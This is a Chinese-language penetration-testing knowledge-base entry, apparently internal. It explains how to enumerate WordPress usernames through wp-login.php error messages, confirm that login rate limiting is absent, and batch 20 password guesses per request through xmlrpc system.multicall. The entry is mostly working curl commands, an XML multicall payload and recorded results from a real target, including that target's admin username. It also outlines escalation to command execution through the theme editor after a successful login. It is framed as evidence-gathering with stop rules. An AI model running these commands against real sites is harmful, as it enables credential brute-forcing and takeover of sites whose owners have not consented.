# WordPress wp-login.php 用户名枚举 + 零速率限制（含 xmlrpc multicall 放大信道）

> 换目标只改 `T` 与 `<USER>`。全程零账号 / 零 Cookie（除 `wordpress_test_cookie`）/ 零 Authorization。
> 本条目只讲 **wp-login.php 表单层** 的判据；REST 侧（`/wp-json/wp/v2/users`、`/wp/v2/users/me` Basic Auth）见 kb#28057，WP/Woo 匿名面总清单见 kb#399，xmlrpc multicall 脚本实现见 kb#177。

## 一句话结论

WordPress 默认登录页对「用户存在、口令错误」与「用户名未注册」返回**不同文案 + 不同响应字节数**，零凭据即可二分枚举账号；目标若未装登录失败节流插件，连续错误口令不产生 429/Retry-After/验证码/延迟递增，配合唯一管理员账号即构成**无限速在线口令验证面**。`xmlrpc.php` 的 `system.multicall` 是第二条同样无节流的信道，单次 HTTP 可提交 20 组凭据（放大 20 倍）。

## 前置条件

- 目标为 WordPress，`wp-login.php` 可匿名访问（子目录安装同样成立，如 `/blog/wp-login.php`）。
- 站点未启用登录限速/锁定类插件（Wordfence、Limit Login Attempts Reloaded、Loginizer、iThemes Security、Solid Security 等），也未由 WAF/CDN 施加人机校验。
- 有一条能取到用户名集合的旁路（REST `/wp-json/wp/v2/users`、`?author=N`、sitemap、文章作者页），否则先枚举。
- `curl` 必须 `-sk --noproxy '*'` 直连；平台 mitm 代理会改写响应体/注入挑战页，造成字节数与文案全部失真。
- 口令验证预算：≤50 发/入口、≤5 分钟、串行（本条是「验证面存在」取证，不是字典式压测）。

## 步骤

### S0 基线：先拿 `wordpress_test_cookie`

```bash
T='https://<target>/blog'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -c wl0.txt -o wl_empty.html \
     -w '[%{http_code} LEN:%{size_download}]\n' "$T/wp-login.php"
```

期望：`200`，空表单约 6.3KB，`Set-Cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/blog/`。
**关键**：后续 POST 不带 `testcookie=1` 会走进「Cookies are blocked」分支，不进入凭据校验，得到的字节数毫无意义。

### S1 主判据：存在 vs 不存在的文案与字节差分

```bash
# A) 已存在用户
curl -sk --noproxy '*' -A "$UA" -b wl0.txt -o wl_bad.html \
  -w '[%{http_code} LEN:%{size_download}]\n' \
  -d 'log=<USER>&pwd=WrongPass_zz1&wp-submit=Log+In&testcookie=1' "$T/wp-login.php"

# B) 不存在用户（阴性对照，必做）
curl -sk --noproxy '*' -A "$UA" -b wl0.txt -o wl_bogus.html \
  -w '[%{http_code} LEN:%{size_download}]\n' \
  -d 'log=no_such_user_zz99&pwd=WrongPass_zz1&wp-submit=Log+In&testcookie=1' "$T/wp-login.php"
```

本目标实测：

| 分支 | 状态 | 长度 | 文案 |
|---|---|---|---|
| 存在（`<USER>`） | 200 | 6776 | `Error: The password you entered for the username <USER> is incorrect. Lost your password?` |
| 不存在 | 200 | 6740 | `Error: The username no_such_user_zz99 is not registered on this site. If you are unsure of your username, try your email address instead.` |

判据 = **文案语义不同**（主）+ 字节数差 34B（辅）。状态码两者都是 200，只看状态码会漏判。

> 字节数是**现场依赖**的：本目标另一次连发场景的失败页为 6721B（`-b` cookie 上下文/参数形态差异所致）。所以每次都必须在同一会话、同一参数形态下自建 A/B 两条基线，禁止跨批次硬编码字节数。

### S2 无速率限制判定

```bash
for i in 1 2 3 4 5 6; do
  curl -sk --noproxy '*' -A "$UA" -o /dev/null -D "hdr_$i.txt" \
    -w "attempt#$i -> %{http_code}:%{size_download}:%{time_total}\n" \
    -d "log=<USER>&pwd=BadPass_$i&wp-submit=Log+In&testcookie=1" "$T/wp-login.php"
done
grep -iE '^(HTTP|retry-after|x-ratelimit)' hdr_*.txt
```

本目标实测（间隔约 0.6s）：

```
attempt#1 -> 200:6721:0.638242
attempt#2 -> 200:6721:0.593082
attempt#3 -> 200:6721:0.602383
attempt#4 -> 200:6721:0.577864
attempt#5 -> 200:6721:0.576026
attempt#6 -> 200:6721:0.557713
```

判据：状态码恒定 200、体积恒定、耗时无递增、响应头无 `429` / `Retry-After` / `x-ratelimit-*`、无验证码字段；第 7 次仍 200。
**反过来若出现 429、Retry-After、验证码或延迟线性增长 ⇒ 「无限速」不成立，立即停手**（不得绕过）。

### S3 暴露面收敛：账号集合与注册开关

```bash
curl -sk --noproxy '*' -A "$UA" "$T/wp-json/wp/v2/users?per_page=100"
for i in 1 2 3 4 5; do
  curl -sk --noproxy '*' -A "$UA" -o /dev/null -w "author$i=%{http_code} %{redirect_url}\n" "$T/?author=$i"
done
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w 'register=%{http_code} %{redirect_url}\n' "$T/wp-login.php?action=register"
```

本目标：`users` 仅 1 条 `{"id":1,"name":"reddyrolex","slug":"reddyrolex"}`；`?author=1` → 302 `/blog/author/reddyrolex/`，`?author=2..5` 无 Location；`?action=register` → 302 `.../wp-login.php?registration=disabled`。
⇒ 枚举成本归零（只有一个目标账号），且无法自注册低权账号做对照。

### S4 第二信道：xmlrpc `system.multicall`（单请求 20 组）

```bash
curl -sk --noproxy '*' -A "$UA" -X POST "$T/xmlrpc.php" \
  -H 'Content-Type: text/xml' --data @multicall20.xml \
  -w '\n[%{http_code} %{size_download} %{time_total}]\n'
```

`multicall20.xml` 骨架（`<value><struct>` 重复 20 份，每份换一个口令）：

```xml
<?xml version="1.0"?>
<methodCall>
  <methodName>system.multicall</methodName>
  <params><param><value><array><data>
    <value><struct>
      <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
      <member><name>params</name><value><array><data>
        <value><string><USER></string></value>
        <value><string>PASS_1</string></value>
      </data></array></value></member>
    </struct></value>
    <!-- ... 共 20 组 ... -->
  </data></array></value></param></params>
</methodCall>
```

本目标：`200 / 4467B / 0.577s`，20 个 result block，`SUCCESS BLOCKS = 0`，每条 `{faultCode:403, faultString:"Incorrect username or password."}`，无 429。
判读：`<name>blogName</name>` 或 `<name>isAdmin</name>` 出现即命中；全是 faultCode 403 表示该批不中。
先发 `system.listMethods` 确认含 `system.multicall`；xmlrpc 被禁用时返回 405/`XML-RPC server accepts POST requests only`。

## 判据汇总

| 观测 | 结论 |
|---|---|
| 存在/不存在用户文案语义不同 + 字节数不同（本目标 6776 vs 6740） | 用户名枚举成立 |
| 两者状态码、文案、字节数完全一致 | 枚举不成立（站点做了归一化或安全插件接管） |
| 连发 N 次错误口令：全 200、体积恒定、耗时无递增、无 429/Retry-After/验证码 | 无速率限制成立 |
| 出现 429 / Retry-After / 验证码 / 延迟线性增长 | 限速存在，「无限速」证否，停手 |
| `/wp/v2/users` 只 1 条 + 注册关闭 | 枚举目标唯一，口令验证成本最低 |
| multicall 返回 20 个 faultCode 403、无 429 | 第二条无节流信道成立（批量放大 20×） |
| multicall 返回 `blogName`/`isAdmin` | 口令命中，立即停手并固化会话证据 |

## 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| POST 返回「Cookies are blocked or not supported」或长度异常短 | 缺 `testcookie=1` 或未带 `wordpress_test_cookie`；先在 S0 取 cookie 再 POST |
| 存在/不存在用户字节数完全相同 | 站点装了统一错误文案插件（如 WP Cerber、部分主题），枚举不成立 |
| 全部 403 / Cloudflare「Just a moment」/ 5xx HTML | 走了代理或被 CDN 拦；`--noproxy '*'` 直连，必要时 `--resolve <host>:443:<origin_ip>` |
| 第 3~6 发开始 429 或 302 到锁定页 | 有限速/锁定插件（Limit Login Attempts、Wordfence、Loginizer）；立即停手，不得绕过 |
| `xmlrpc.php` 405 / 返回空 | 站点已禁用 XML-RPC（`XML-RPC server accepts POST requests only` 属正常提示，不是禁用） |
| 字节数与本文不同 | 正常——主题/插件会改变页面体积；只用**同批次 A/B 对照**做判据 |

## 定级与边界

- **medium**：账号枚举本身只算 low~medium；真正抬升的是「唯一管理员账号 + 两条均无节流的凭据验证信道」，等于把在线口令验证成本压到最低。若站点多账号、注册开放，价值显著下降。
- **必须分开写**：① 枚举成立；② 无速率限制成立；③ 是否命中口令。本次 20 组派生候选（站点/域名/品牌派生的口令，属猜测候选、**全部未命中、不是有效凭据**）→ 记为阴性，**不得**写成「存在弱口令」。
- 命中管理员会话后的常见链路：主题/插件编辑器写 PHP → 命令执行；`wp-config.php` 的 DB 凭据 → 同主机数据库横向。评估时按实际可达性写，不要预设。

## 关联条目（避免重复劳动）

- kb#28057：REST 侧 `/wp/v2/users` 匿名枚举 + `/users/me` 三态判据 + Authorization 头穿透（枚举的**另一条取证路径**）。
- kb#399：WP/Woo 匿名面总清单（版本泄露 / Store API 非授权写 / xmlrpc 批量，context 级）。
- kb#177：`system.multicall` 批量爆破脚本实现（本条只给信道判据，脚本用它）。